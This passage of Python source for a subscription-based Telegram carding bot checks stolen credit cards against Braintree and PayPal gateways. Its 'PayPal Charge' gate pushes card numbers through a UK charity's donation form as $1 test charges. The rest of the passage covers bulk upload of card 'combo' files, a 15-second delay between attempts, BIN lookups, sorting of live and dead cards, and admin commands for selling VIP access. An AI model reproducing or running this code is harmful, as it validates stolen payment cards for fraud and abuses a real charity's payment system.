            'braintree-sdk-version': '3.32.0-payments-sdk-dev',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'paypal-client-metadata-id': '7d9928a1f3f1fbc240cfd71a3eefe835',
            'referer': 'https://assets.braintreegateway.com/',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'cross-site',
            'user-agent': user_agent,
        }
        
        json_data = {
            'payment_source': {
                'card': {
                    'number': n,
                    'expiry': f'20{yy}-{mm}',
                    'security_code': cvc,
                    'attributes': {
                        'verification': {
                            'method': 'SCA_WHEN_REQUIRED',
                        },
                    },
                },
            },
            'application_context': {
                'vault': False,
            },
        }
        
        response = r.post(
            f'https://cors.api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
            headers=headers,
            json=json_data,
        )
            
        data_mp = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://www.okfp.org.uk/donate'),
            'give-form-url': (None, 'https://www.okfp.org.uk/donate'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data_mp.content_type,
            'origin': 'https://okfp.org.uk',
            'referer': 'https://www.okfp.org.uk/donate',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        }
        
        params = {
            'action': 'give_paypal_commerce_approve_order',
            'order': tok,
        }
        
        response = r.post(
            'https://okfp.org.uk/wp-admin/admin-ajax.php',
            params=params,
            cookies=r.cookies,
            headers=headers,
            data=data_mp
        )
        
        text = response.text
        if 'true' in text or 'sucsess' in text:    
            return "Charge 1.00$ ✅"
        elif 'INSUFFICIENT_FUNDS' in text:
            return 'INSUFFICIENT_FUNDS'
        elif 'DO_NOT_HONOR' in text:
            return "Do not honor"
        elif 'ACCOUNT_CLOSED' in text:
            return "Account closed"
        elif 'PAYER_ACCOUNT_LOCKED_OR_CLOSED' in text:
            return "Account closed"
        elif 'LOST_OR_STOLEN' in text:
            return "LOST OR STOLEN"
        elif 'CVV2_FAILURE' in text:
            return "Card Issuer Declined CVV"
        elif 'SUSPECTED_FRAUD' in text:
            return "SUSPECTED FRAUD"
        elif 'INVALID_ACCOUNT' in text:
            return 'INVALID_ACCOUNT'
        elif 'REATTEMPT_NOT_PERMITTED' in text:
            return "REATTEMPT NOT PERMITTED"
        elif 'ACCOUNT BLOCKED BY ISSUER' in text:
            return "ACCOUNT_BLOCKED_BY_ISSUER"
        elif 'ORDER_NOT_APPROVED' in text:
            return 'ORDER_NOT_APPROVED'
        elif 'PICKUP_CARD_SPECIAL_CONDITIONS' in text:
            return 'PICKUP_CARD_SPECIAL_CONDITIONS'
        elif 'PAYER_CANNOT_PAY' in text:
            return "PAYER CANNOT PAY"
        elif 'GENERIC_DECLINE' in text:
            return 'GENERIC_DECLINE'
        elif 'COMPLIANCE_VIOLATION' in text:
            return "COMPLIANCE VIOLATION"
        elif 'TRANSACTION_NOT PERMITTED' in text:
            return "TRANSACTION NOT PERMITTED"
        elif 'PAYMENT_DENIED' in text:
            return 'PAYMENT_DENIED'
        elif 'INVALID_TRANSACTION' in text:
            return "INVALID TRANSACTION"
        elif 'RESTRICTED_OR_INACTIVE_ACCOUNT' in text:
            return "RESTRICTED OR INACTIVE ACCOUNT"
        elif 'SECURITY_VIOLATION' in text:
            return 'SECURITY_VIOLATION'
        elif 'DECLINED_DUE_TO_UPDATED_ACCOUNT' in text:
            return "DECLINED DUE TO UPDATED ACCOUNT"
        elif 'INVALID_OR_RESTRICTED_CARD' in text:
            return "INVALID CARD"
        elif 'EXPIRED_CARD' in text:
            return "EXPIRED CARD"
        elif 'CRYPTOGRAPHIC_FAILURE' in text:
            return "CRYPTOGRAPHIC FAILURE"
        elif 'TRANSACTION_CANNOT_BE_COMPLETED' in text:
            return "TRANSACTION CANNOT BE COMPLETED"
        elif 'DECLINED_PLEASE_RETRY' in text:
            return "DECLINED PLEASE RETRY LATER"
        elif 'TX_ATTEMPTS_EXCEED_LIMIT' in text:
            return "EXCEED LIMIT"
        else:
            try:
                result = response.json()['data']['error']
                return result
            except:
                return "UNKNOWN_ERROR"
    except Exception as e:
        return f"Gate Error: {str(e)}"

# ========== دوال مساعدة ==========
def analyze_result(text, charge_gate=False):
    """تحليل نتيجة الفحص"""
    pattern = r'Reason: (.+?)\s*</li>'
    match = re.search(pattern, text)
    
    if match:
        result = match.group(1)
        if 'risk_threshold' in text:
            return "RISK: Retry this BIN later."
    else:
        if 'added' in text or 'Payment method successfully added.' in text:
            if charge_gate:
                return "Charge 0.50$ ✅"
            return "Approved ✅"
        else:
            try:
                result = text.split('Status code ')[1].split('<')[0]
            except:
                result = 'Unknown Response'
    
    if 'risk_threshold' in result:
        return "RISK: Retry this BIN later."
    elif 'You cannot add a new payment method so soon after the previous one' in result:
        return "Please wait for 20 seconds."
    elif 'Nice! New payment method added' in result or 'Payment method successfully added.' in result:
        if charge_gate:
            return 'Charge 0.50$ ✅'
        return 'Approved ✅'
    elif 'Duplicate card exists in the vault.' in result:
        return 'Approved ✅! - Duplicate'
    elif "avs: Gateway Rejected: avs" in result or "avs_and_cvv: Gateway Rejected: avs_and_cvv" in result or "cvv: Gateway Rejected: cvv" in result:
        return 'Approved ✅! - AVS-CVV'
    elif "Invalid postal code" in result or "CVV." in result:
        return 'Approved ✅! - Invalid postal code and cvv'
    elif "Card Issuer Declined CVV" in result:
        return 'Approved ✅! - Declined CVV'
    elif not re.search(r'[A-Za-z]', result) and not re.search(r'[0-9]', result):
        return 'Approved ✅!'
    else:
        return result

def reg(cc):
    """تنسيق الكارت"""
    regex = r'\d+'
    matches = re.findall(regex, cc)
    match = ''.join(matches)
    
    if len(match) < 16:
        return None
    
    n = match[:16]
    mm = match[16:18]
    yy = match[18:20]
    
    if yy == '20':
        yy = match[18:22]
        if n.startswith("3"):
            cvc = match[22:26]
        else:
            cvc = match[22:25]
    else:
        if n.startswith("3"):
            cvc = match[20:24]
        else:
            cvc = match[20:23]
    
    if not re.match(r'^\d{16}$', n) or not re.match(r'^\d{3,4}$', cvc):
        return None
    
    return f"{n}|{mm}|{yy}|{cvc}"

def dato(zh):
    """الحصول على معلومات البن"""
    try:
        api_url = requests.get("https://bins.antipublic.cc/bins/" + zh, timeout=5).json()
        brand = api_url.get("brand", "unknown")
        card_type = api_url.get("type", "unknown")
        level = api_url.get("level", "unknown")
        bank = api_url.get("bank", "unknown")
        country_name = api_url.get("country_name", "unknown")
        country_flag = api_url.get("country_flag", "🏳️")
        
        return f'''• BIN Info : {brand} - {card_type} - {level}
• Bank : {bank} - {country_flag}
• Country : {country_name} [ {country_flag} ]'''
    except:
        return 'No info'

# ========== نظام الاشتراكات ==========
def check_user_plan(user_id):
    """التحقق من اشتراك المستخدم"""
    with open('data.json', 'r') as file:
        json_data = json.load(file)
    
    if str(user_id) in json_data:
        user_plan = json_data[str(user_id)].get('plan', 'Free - Not Subscribed')
        timer = json_data[str(user_id)].get('timer', None)
        
        if user_plan != 'Free - Not Subscribed' and timer:
            try:
                date_str = timer.split('.')[0]
                provided_time = datetime.strptime(date_str, "%Y-%m-%d %H:%M")
                current_time = datetime.now()
                if current_time <= provided_time:
                    return True
            except:
                return False
    return False

def update_subscription_status():
    """تحديث حالة الاشتراكات"""
    try:
        with open('data.json', 'r') as file:
            json_data = json.load(file)
        
        current_time = datetime.now()
        updated = False
        
        for user_id, user_data in json_data.items():
            timer_str = user_data.get('timer', None)
            if timer_str:
                try:
                    expiration_time = datetime.strptime(timer_str, "%Y-%m-%d %H:%M")
                    if current_time > expiration_time:
                        user_data['plan'] = 'Free - Not Subscribed'
                        if 'timer' in user_data:
                            del user_data['timer']
                        updated = True
                except:
                    pass
        
        if updated:
            with open('data.json', 'w') as file:
                json.dump(json_data, file, indent=2, ensure_ascii=False)
    except:
        pass

def schedule_check():
    """جدولة التحقق من الاشتراكات"""
    while True:
        update_subscription_status()
        time.sleep(60)

threading.Thread(target=schedule_check, daemon=True).start()

# ========== أوامر البوت ==========
@bot.message_handler(commands=["start"])
def start(message):
    def my_function():
        name = message.from_user.first_name
        with open('data.json', 'r') as file:
            json_data = json.load(file)
        
        id = str(message.from_user.id)
        
        if id not in json_data:
            json_data[id] = {"plan": "Free - Not Subscribed"}
            with open('data.json', 'w') as json_file:
                json.dump(json_data, json_file, ensure_ascii=False, indent=4)
        
        BL = json_data[id].get('plan', 'Free - Not Subscribed')
        
        if BL == 'Free - Not Subscribed':
            keyboard = types.InlineKeyboardMarkup()
            contact_button = types.InlineKeyboardButton(text="ϟ Programmer - ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .", url="https://t.me/fox_xb")
            keyboard.add(contact_button)
            bot.send_message(message.chat.id, 
                f'''<b>ϟ Welcome Dear -> {name} ϟ
ϟ Youre Not Subscribed in Check World Bot ❌

ϟ For Show Bot Prices Send -> /prices
ϟ Programmer ~ @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 . </b>''', 
                reply_markup=keyboard)
            return
        
        keyboard = types.InlineKeyboardMarkup()
        contact_button = types.InlineKeyboardButton(text="ϟ Our Channel ϟ", url="https://t.me/GGSSG63")
        keyboard.add(contact_button)
        
        bot.send_message(message.chat.id,
            f'''<strong>ϟ Welcome -> {name} ϟ
- Your Subscription is Active ✅

- For Show check commands Send -> /cmds
- For Check The Combo CC File Send The Combo And Choose The Gate ✅

ϟ - Programmer • @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 . ϟ</strong>''',
            reply_markup=keyboard)
    
    threading.Thread(target=my_function).start()

@bot.message_handler(commands=["cmds"])
def cmds(message):
    with open('data.json', 'r') as file:
        json_data = json.load(file)
    
    id = str(message.from_user.id)
    BL = json_data.get(id, {}).get('plan', 'Free - Not Subscribed')
    name = message.from_user.first_name
    
    keyboard = types.InlineKeyboardMarkup()
    contact_button = types.InlineKeyboardButton(text=f"ϟ {BL} ϟ", callback_data='plan')
    keyboard.add(contact_button)
    
    bot.send_message(message.chat.id, '''<b> 
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: Braintree Auth 1
[ϟ] Format: /chk card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: Braintree Auth 2
[ϟ] Format: /cc card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: Braintree Auth 3
[ϟ] Format: /b3 card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: Braintree Auth 4
[ϟ] Format: /sa card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: Braintree Charge 0.50$
[ϟ] Format: /ba card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: PayPal Charge 1.00$ NEW!
[ϟ] Format: /ppc card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: PayPal Custem 1.00$
[ϟ] Format: /pp card|month|year|cvv
[ϟ] Condition: ON! ✅
[ϟ] Type: Only-Vip-User
━━━━━━━━━━━━━━━━━━━
[ϟ] Name: BIN Info Lookup
[ϟ] Format: /bin BIN
[ϟ] Condition: ON! ✅
[ϟ] Type: Free For All ✅
━━━━━━━━━━━━━━━━━━━
ϟ - We will adding More Gates....</b>''', reply_markup=keyboard)

@bot.message_handler(content_types=["document"])
def handle_document(message):
    name = message.from_user.first_name
    user_id = str(message.from_user.id)
    
    if not check_user_plan(user_id):
        keyboard = types.InlineKeyboardMarkup()
        contact_button = types.InlineKeyboardButton(text="ϟ Programmer - ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .", url="https://t.me/fox_xb")
        keyboard.add(contact_button)
        bot.send_message(message.chat.id,
            f'''<b>• Welcome Dear » {name}
- Youre Not Subscribed in BOT ❌

• For Show Bot Priced Send /prices
- Programmer ~ @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 . - @fox_xb </b>''',
            reply_markup=keyboard)
        return
    
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        with open("combo.txt", "wb") as w:
            w.write(downloaded_file)
        
        keyboard = types.InlineKeyboardMarkup(row_width=1)
        br1 = types.InlineKeyboardButton(text="ϟ Braintree Auth 1 ϟ", callback_data='br')
        br2 = types.InlineKeyboardButton(text="ϟ Braintree Auth 2 ϟ", callback_data='br2')
        br3 = types.InlineKeyboardButton(text="ϟ Braintree Auth 3 ϟ", callback_data='br3')
        br4 = types.InlineKeyboardButton(text="ϟ Braintree Auth 4 ϟ", callback_data='br4')
        charge_btn = types.InlineKeyboardButton(text="ϟ Braintree Charge 0.50$ ϟ", callback_data='charge')
        paypal_charge_btn = types.InlineKeyboardButton(text="ϟ PayPal Charge 1.00$ NEW! ϟ", callback_data='ppcharge')
        paypal_btn = types.InlineKeyboardButton(text="ϟ PayPal Custem 1.00$ ϟ", callback_data='ggg')
        
        keyboard.add(br1, br2, br3, br4, charge_btn, paypal_charge_btn, paypal_btn)
        
        bot.reply_to(message, text='ϟ Chose The Gateway You Want to use from Bellow', reply_markup=keyboard)
    except Exception as e:
        bot.reply_to(message, f"Error: {str(e)}")

# ========== نظام إدارة البوابات ==========
@bot.message_handler(commands=['gate'])
def show_gate_menu(message):
    if str(message.from_user.id) in ADMINS:
        markup = types.InlineKeyboardMarkup(row_width=1)
        
        toggle_br1 = '✅' if check_enabled_br1 else '❌'
        toggle_br2 = '✅' if check_enabled_br2 else '❌'
        toggle_br3 = '✅' if check_enabled_br3 else '❌'
        toggle_br4 = '✅' if check_enabled_br4 else '❌'
        toggle_ch1 = '✅' if check_enabled_ch1 else '❌'
        toggle_ppc = '✅' if check_enabled_ppc else '❌'
        
        br1_button = types.InlineKeyboardButton(f"Braintree Auth 1 ({toggle_br1})", callback_data='toggle_br1')
        br2_button = types.InlineKeyboardButton(f"Braintree Auth 2 ({toggle_br2})", callback_data='toggle_br2')
        br3_button = types.InlineKeyboardButton(f"Braintree Auth 3 ({toggle_br3})", callback_data='toggle_br3')
        br4_button = types.InlineKeyboardButton(f"Braintree Auth 4 ({toggle_br4})", callback_data='toggle_br4')
        ch1_button = types.InlineKeyboardButton(f"Braintree Charge 0.50$ ({toggle_ch1})", callback_data='toggle_ch1')
        ppc_button = types.InlineKeyboardButton(f"PayPal Charge 1.00$ ({toggle_ppc})", callback_data='toggle_ppc')
        limits_button = types.InlineKeyboardButton(f"Gate limits ({MAX_LINES})", callback_data='set_limits')
        
        markup.add(br1_button, br2_button, br3_button, br4_button, ch1_button, ppc_button, limits_button)
        bot.send_message(message.chat.id, "Choose an option:", reply_markup=markup)
    else:
        bot.send_message(message.chat.id, 'You are not the owner 🤍')

@bot.callback_query_handler(func=lambda call: call.data.startswith('toggle_') or call.data == 'set_limits')
def handle_toggle(call):
    global check_enabled_br1, check_enabled_br2, check_enabled_br3, check_enabled_br4, check_enabled_ch1, check_enabled_ppc, MAX_LINES
    
    if call.data == 'toggle_br1':
        check_enabled_br1 = not check_enabled_br1
    elif call.data == 'toggle_br2':
        check_enabled_br2 = not check_enabled_br2
    elif call.data == 'toggle_br3':
        check_enabled_br3 = not check_enabled_br3
    elif call.data == 'toggle_br4':
        check_enabled_br4 = not check_enabled_br4
    elif call.data == 'toggle_ch1':
        check_enabled_ch1 = not check_enabled_ch1
    elif call.data == 'toggle_ppc':
        check_enabled_ppc = not check_enabled_ppc
    elif call.data == 'set_limits':
        bot.send_message(call.message.chat.id, "Please enter the new limit value for Gate limits as /set_limit 1500")
        return
    
    # تحديث القائمة
    show_gate_menu(call.message)

@bot.message_handler(commands=['set_limit'])
def set_limit(message):
    global MAX_LINES
    try:
        if len(message.text.split()) == 2 and message.text.split()[1].isdigit():
            new_limit = int(message.text.split()[1])
            MAX_LINES = new_limit
            bot.reply_to(message, f"Gate limit has been set to {MAX_LINES}.")
            show_gate_menu(message)
        else:
            bot.reply_to(message, "Please use the correct format: /set_limit 1500.")
    except Exception as e:
        bot.reply_to(message, f"Error: {e}")

# ========== أوامر فحص الكروت الفردية ==========
def handle_single_check(message, gate_func, gate_name, enabled_var):
    user_id = message.chat.id
    
    if not enabled_var:
        bot.reply_to(message, "<b>- Gateway is under maintenance ❌.</b>")
        return
    
    current_time = datetime.now()
    if user_id in command_usage:
        last_time = command_usage[user_id]
        time_diff = (current_time - last_time).seconds
        if time_diff < 30:
            bot.reply_to(message, f"<b>Try again after {30 - time_diff} seconds.</b>")
            return
    
    command_usage[user_id] = current_time
    
    if not check_user_plan(user_id):
        bot.reply_to(message, f'''- Welcome Dear ♡!
You are Not Subscribed ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 . BOT !❌

Your ID : {message.chat.id}
Programmer - @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .''')
        return
    
    cc_text = message.text.split(' ', 1)[1] if ' ' in message.text else ''
    if not cc_text:
        bot.reply_to(message, "<b>Please provide card details. Format: /chk card|month|year|cvv</b>")
        return
    
    ko = bot.reply_to(message, '- Please Wait Checking your Card...⌛').message_id
    start_time = time.time()
    
    try:
        last = gate_func(cc_text)
    except Exception as e:
        last = f'Gateway Error ❌: {str(e)}'
    
    end_time = time.time()
    execution_time = end_time - start_time
    
    # إعداد الرسائل
    bin_info = dato(cc_text[:6]) if cc_text and len(cc_text) >= 6 else "No BIN info"
    
    approved_msg = f'''<b>• Approved ✅

ϟ Card ->  <code>{cc_text}</code>
ϟ Status -> {last}
ϟ Gate -> {gate_name}

{bin_info}

ϟ Time -> {"{:.1f}".format(execution_time)} Seconds. 
ϟ - Programmer -> @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .⚡</b>'''
    
    declined_msg = f'''<b>• Declined ❌

ϟ Card ->  <code>{cc_text}</code>
ϟ Status -> {last}
ϟ Gate -> {gate_name}

{bin_info}

ϟ Time -> {"{:.1f}".format(execution_time)} Seconds. 
ϟ - Programmer -> @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .⚡</b>'''
    
    cvc_msg = f'''<b>• Cvv Card ☑️        
--------------------------------------------
- Card -> <code>{cc_text}</code>
- Message -> {last}
- GateWay -> {gate_name}
--------------------------------------------
{bin_info}
- Process Time -> {"{:.1f}".format(execution_time)} Seconds. 
--------------------------------------------
- Programmer • @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .</b>'''
    
    # تحديد نوع الرسالة
    if 'CVV' in last or 'CCN' in last:
        bot.edit_message_text(text=cvc_msg, chat_id=message.chat.id, message_id=ko)
    elif "Funds" in last or 'Invalid postal' in last or 'Charge' in last or 'added' in last or 'Duplicate' in last or 'Approved' in last:
        bot.edit_message_text(text=approved_msg, chat_id=message.chat.id, message_id=ko)
    else:
        bot.edit_message_text(text=declined_msg, chat_id=message.chat.id, message_id=ko)

# تعريف الأوامر الفردية
@bot.message_handler(func=lambda message: message.text.lower().startswith(('.chk', '/chk')))
def chk_handler(message):
    handle_single_check(message, Tele, "Braintree Auth 1", check_enabled_br1)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.cc', '/cc')))
def cc_handler(message):
    handle_single_check(message, Tele2, "Braintree Auth 2", check_enabled_br2)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.b3', '/b3')))
def b3_handler(message):
    handle_single_check(message, Tele3, "Braintree Auth 3", check_enabled_br3)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.sa', '/sa')))
def sa_handler(message):
    handle_single_check(message, notauto, "Braintree Auth 4", check_enabled_br4)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.ba', '/ba')))
def ba_handler(message):
    handle_single_check(message, Tele4, "Braintree Charge 0.50$", check_enabled_ch1)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.ppc', '/ppc')))
def ppc_handler(message):
    handle_single_check(message, paypal_charge_gate, "PayPal Charge 1.00$", check_enabled_ppc)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.pp', '/pp')))
def pp_handler(message):
    handle_single_check(message, paypal, "PayPal Custem 1.00$", True)

@bot.message_handler(func=lambda message: message.text.lower().startswith(('.bin', '/bin')))
def bin_handler(message):
    cc_text = message.text.split(' ', 1)[1] if ' ' in message.text else ''
    if not cc_text:
        bot.reply_to(message, "<b>Please provide BIN. Format: /bin 123456</b>")
        return
    
    bot.reply_to(message, f'''<b>ϟ BIN Info Lookup  🔍
    
ϟ - BIN -></b> <code>{cc_text}</code>

<b>{dato(cc_text[:6])}</b>''')

# ========== نظام الفحص الجماعي ==========
def start_mass_check(call, gate_func, gate_name, enabled_var):
    user_id = str(call.from_user.id)
    
    if not enabled_var:
        bot.send_message(call.message.chat.id, "- Gateway is under maintenance ❌.")
        return
    
    if user_id in stopuser and stopuser[user_id].get('status') == 'start':
        bot.send_message(call.message.chat.id, 
            "- You Are Already Checking A Combo. 🔄 Please Wait Until It Finishes Or Stop It Manually.")
        return
    
    def check_thread():
        gate = gate_name
        dd = live = cm = 0
        
        # إعداد واجهة التتبع
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton("- [ CARD ]", callback_data='u8')
        status = types.InlineKeyboardButton("- Status & Message ", callback_data='u8')
        cm3 = types.InlineKeyboardButton("- Approved ✅-> Number ", callback_data='x')
        ccn = types.InlineKeyboardButton("- CVV & CCN✅-> Number ", callback_data='x')
        cm4 = types.InlineKeyboardButton("- Declined ❌-> Number ", callback_data='x')
        cm5 = types.InlineKeyboardButton("- Total ⚡-> Number ", callback_data='x')
        stop = types.InlineKeyboardButton("- For Stop Check 🔍", callback_data='stop')
        mes.add(cm1, status, cm3, ccn, cm4, cm5, stop)
        
        msg = bot.edit_message_text(chat_id=call.message.chat.id, 
                                   message_id=call.message.message_id,
                                   text="- Please Wait Processing Your File ..",
                                   reply_markup=mes)
        
        try:
            with open("combo.txt", 'r') as file:
                lines = file.readlines()
                total_lines = len(lines)
            
            if total_lines > MAX_LINES:
                bot.send_message(call.message.chat.id,
                    f"""- 𝐁𝐀𝐃 𝐁𝐑𝐎 ❌

• 𝐓𝐇𝐄 𝐌𝐀𝐗 𝐂𝐂 𝐋𝐈𝐌𝐈𝐓 𝐈𝐒 {MAX_LINES} ✅

• 𝐂𝐇𝐄𝐂𝐊 𝐘𝐎𝐔𝐑 𝐅𝐈𝐋𝐄 𝐀𝐍𝐃 𝐓𝐑𝐘 𝐀𝐆𝐀𝐈𝐍 📣""")
                return
            
            stopuser[user_id] = {'status': 'start'}
            
            for cc in lines:
                if stopuser[user_id]['status'] == 'stop':
                    bot.send_message(call.message.chat.id, '- Done Stop Check Cards 📣⚡')
                    del stopuser[user_id]
                    return
                
                start_time = time.time()
                try:
                    last = str(gate_func(cc.strip()))
                    cm += 1
                except Exception as e:
                    last = f"RISK: gateway_error - {str(e)}"
                
                # تحديث الواجهة
                mes = types.InlineKeyboardMarkup(row_width=1)
                cm1 = types.InlineKeyboardButton(f"- 𝘾𝘾 • {cc.strip()}", callback_data='u8')
                status = types.InlineKeyboardButton(f"- 𝙎𝙩𝙖𝙩𝙪𝙨 • {last}", callback_data='u8')
                cm3 = types.InlineKeyboardButton(f"- 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 !✅ • {live}", callback_data='x')
                cm4 = types.InlineKeyboardButton(f"- 𝗗𝗘𝗖𝗜𝗡𝗘𝗗 !❌ • {dd}", callback_data='x')
                cm5 = types.InlineKeyboardButton(f"• {total_lines} / {cm} •", callback_data='x')
                stop_btn = types.InlineKeyboardButton("- Stop Check 🚷", callback_data='stop')
                mes.add(cm1, status, cm3, cm4, cm5, stop_btn)
                
                end_time = time.time()
                execution_time = end_time - start_time
                
                bot.edit_message_text(chat_id=call.message.chat.id,
                                     message_id=msg.message_id,
                                     text=f'''<b>- Please Wait Checking Your Cards 💫
- Gate -> {gate} 💫
- Programmer -> @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 . </b>''',
                                     reply_markup=mes)
                
                # إعداد رسالة النتيجة
                bin_info = dato(cc[:6]) if cc and len(cc) >= 6 else "No BIN info"
                result_msg = f'''<b>{'✅ Approved' if 'Approved' in last or 'Charge' in last else '❌ Declined'}

ϟ Card ->  <code>{cc.strip()}</code>
ϟ Status -> {last}
ϟ Gate -> {gate}

{bin_info}

ϟ Time -> {"{:.1f}".format(execution_time)} Seconds. 
ϟ - Programmer -> @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .⚡</b>'''
                
                if "Funds" in last or 'Invalid postal' in last or 'avs' in last or 'added' in last or 'Duplicate' in last or 'Approved' in last or 'CVV' in last or 'Charge' in last:
                    live += 1
                    bot.send_message(call.from_user.id, result_msg)
                else:
                    dd += 1
                
                time.sleep(15)
            
            del stopuser[user_id]
            bot.send_message(call.message.chat.id, '- Done Check All Cards ✅\n - Programmer • @fox_xb | ˛ 𝖳𝗁𝖾 𝖻𝗋𝗈𝗄 .')
            
        except Exception as error:
            bot.send_message(ADMIN_ID, f'Error -> {error}')
            if user_id in stopuser:
                del stopuser[user_id]
    
    threading.Thread(target=check_thread).start()

@bot.callback_query_handler(func=lambda call: call.data == 'br')
def br_callback(call):
    start_mass_check(call, Tele, "Braintree Auth 1", check_enabled_br1)

@bot.callback_query_handler(func=lambda call: call.data == 'br2')
def br2_callback(call):
    start_mass_check(call, Tele2, "Braintree Auth 2", check_enabled_br2)

@bot.callback_query_handler(func=lambda call: call.data == 'br3')
def br3_callback(call):
    start_mass_check(call, Tele3, "Braintree Auth 3", check_enabled_br3)

@bot.callback_query_handler(func=lambda call: call.data == 'br4')
def br4_callback(call):
    start_mass_check(call, notauto, "Braintree Auth 4", check_enabled_br4)

@bot.callback_query_handler(func=lambda call: call.data == 'charge')
def charge_callback(call):
    start_mass_check(call, Tele4, "Braintree Charge 0.50$", check_enabled_ch1)

@bot.callback_query_handler(func=lambda call: call.data == 'ppcharge')
def ppcharge_callback(call):
    start_mass_check(call, paypal_charge_gate, "PayPal Charge 1.00$", check_enabled_ppc)

@bot.callback_query_handler(func=lambda call: call.data == 'ggg')
def paypal_callback(call):
    start_mass_check(call, paypal, "PayPal Custem 1.00$", True)

@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def stop_callback(call):
    user_id = str(call.from_user.id)
    if user_id in stopuser and stopuser[user_id]['status'] == 'start':
        stopuser[user_id]['status'] = 'stop'
        bot.send_message(call.message.chat.id, '- Stopping Check...')
    else:
        bot.send_message(call.message.chat.id, '- No ongoing check to stop.')

# ========== أوامر الإدارة ==========
@bot.message_handler(commands=['menu'])
def admin_menu(message):
    if str(message.from_user.id) in MY_ID:
        bot.reply_to(message, '''- Welcome My Boss ♡
- Start Check Bot ¦ /start
- Add New Subscriber ¦ /add + ID + HOURS
- Total Bot Users ¦ /tot
- Send Msg For All ¦ /kil + msg
- Delete A Subsc ¦ /dele + ID
- Show Sub's ID's ¦ /sh
- Stop And Start The Gate's /gate
- Generate Code ¦ /code 1h
------------------------------------
• Programmer ¦ @fox_xb
• Channel ¦ @Pythonln''')
    else:
        bot.reply_to(message, "You are not authorized.")

@bot.message_handler(commands=['add'])
def add_user(message):
    if str(message.from_user.id) not in MY_ID:
        bot.reply_to(message, "Unauthorized")
        return
    
    try:
        parts = message.text.split()
        if len(parts) != 3:
            bot.reply_to(message, "Format: /add USER_ID HOURS")
            return
        
        user_id = parts[1]
        hours = int(parts[2])
        
        expiry_time = datetime.now() + timedelta(hours=hours)
        expiry_str = expiry_time.strftime("%Y-%m-%d %H:%M")
        
        with open('data.json', 'r') as f:
            data = json.load(f)
        
        data[user_id] = {
            "timer": expiry_str,
            "plan": "VIP Subscribed"
        }
        
        with open('data.json', 'w') as f:
            json.dump(data, f, indent=4, ensure_ascii=False)
        
        bot.reply_to(message, f"User {user_id} added for {hours} hours. Expires: {expiry_str}")
    except Exception as e:
        bot.reply_to(message, f"Error: {str(e)}")

@bot.message_handler(commands=['tot'])
def total_users(message):
    if str(message.from_user.id) not in MY_ID:
        bot.reply_to(message, "Unauthorized")
        return
